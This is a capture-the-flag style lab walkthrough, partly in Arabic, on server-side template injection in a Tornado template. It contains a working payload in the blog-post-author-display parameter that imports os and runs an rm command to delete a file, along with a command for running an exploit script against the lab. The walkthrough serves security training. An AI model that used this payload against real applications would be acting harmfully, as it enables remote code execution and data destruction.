# Basic server-side template injection (code context)

## 1. Lab overview

تُستخدم قيمة `blog-post-author-display` داخل تعبير قالب Tornado. يمكن الخروج من التعبير وإدراج تعليمات Python.

## 2. Objective

استغلال قالب Tornado لحذف الملف `/home/carlos/morale.txt`.

## 3. Walkthrough

يغيّر الطلب `POST /my-account/change-blog-post-author-display` قيمة الاسم الظاهر فوق التعليق.

![السياق القابل للتحكم](img/1.png)

اختبر `user.name}}{{7*7}}`؛ ظهور `49` بعد الاسم يثبت وجود الحقن في code context.

![تأكيد SSTI](img/2.png)

استخدم كتلة `{% import os %}` مع `os.system` لحذف ملف Carlos ثم أعد تحميل التعليق.

![تنفيذ Python](img/3.png)

Use the following lab-specific payload in the indicated parameter or template:

```text
blog-post-author-display=user.name}}{%25+import+os+%}{{os.system('rm%20/home/carlos/morale.txt')}
```

## 4. Python script

`exploit.py` submits the lab-specific payload. It was not executed during repository maintenance.

```bash
python3 exploit.py --host https://YOUR-LAB-ID.web-security-academy.net --cookie YOUR_SESSION_COOKIE
```
